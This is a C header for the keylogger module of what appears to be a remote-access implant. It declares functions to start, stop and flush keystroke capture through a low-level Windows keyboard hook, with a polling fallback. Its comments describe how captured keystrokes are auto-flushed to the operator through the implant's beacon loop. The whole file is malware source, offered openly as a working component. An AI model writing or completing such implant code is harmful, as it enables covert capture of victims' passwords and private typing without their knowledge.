#ifndef IMPLANT_KEYLOG_H
#define IMPLANT_KEYLOG_H

/*
 * Keystroke capture (wire task type 20 "keylog"; docs/protocol.md
 * "Keylogger"). In-implant, no injection: a WH_KEYBOARD_LL hook on a
 * dedicated thread with its own message pump, falling back to
 * GetAsyncKeyState polling when the hook cannot be installed. The state
 * is a singleton - one keylog session per implant at a time.
 */

#include "implant.h"

#define KEYLOG_DEFAULT_MAX (256 * 1024) /* buffer cap when args omit 'max' */
#define KEYLOG_POLL_MS 50               /* polling-fallback tick */

/* Capture mode actually in effect (reported in the start result). */
typedef enum {
    KEYLOG_MODE_HOOK = 0, /* WH_KEYBOARD_LL hook thread */
    KEYLOG_MODE_POLL      /* GetAsyncKeyState polling fallback */
} keylog_mode;

typedef struct {
    int         active;    /* 1 while a session is running */
    keylog_mode mode;      /* mode in effect (valid while active) */
    uint32_t    interval;  /* auto-flush seconds, 0 = manual only */
    uint32_t    max_bytes; /* buffer cap */
    uint64_t    task_id;   /* the task that started the session; auto-flush
                            * results are reported against this id */
} keylog_state;

/* Starts a capture session. task_id: the start task's id (auto-flush
 * results ride it). interval: auto-flush period in seconds (0 disables;
 * the beacon loop calls keylog_pump every cycle). max_bytes: buffer cap
 * (0 -> KEYLOG_DEFAULT_MAX). Fills *mode_out with the mode in effect.
 * Returns 0 (started), 1 (already active; *mode_out = current mode) or
 * -1 (required APIs missing / session setup failed). */
int keylog_start(uint64_t task_id, uint32_t interval, uint32_t max_bytes,
                 keylog_mode *mode_out);

/* Stops the session: hook removed / polling stopped, thread joined, and
 * the FULL buffer (everything since start, not just the delta) appended
 * to *out (caller sb_init's it). Returns 0, or -1 when not running. */
int keylog_stop(strbuf *out);

/* Appends the delta captured since the last flush/stop/start to *out and
 * advances the mark (buffer retained). Returns 0, or -1 when not
 * running. An empty delta is success with an empty *out. */
int keylog_flush(strbuf *out);

/* Copies the current state into *st. Returns 1 when a session is active,
 * 0 when idle (*st is still filled, with active = 0). */
int keylog_state_get(keylog_state *st);

/* Beacon-loop auto-flush pump: when a session is active with an interval
 * and the period has elapsed since the last flush, appends the delta to
 * *out (caller serializes + queues it as a result against the start
 * task) and returns 1; returns 0 when idle, the interval has not
 * elapsed, or the delta is empty. Non-blocking: the beacon's sleep
 * cycle must not stall on it. */
int keylog_pump(strbuf *out);

#endif /* IMPLANT_KEYLOG_H */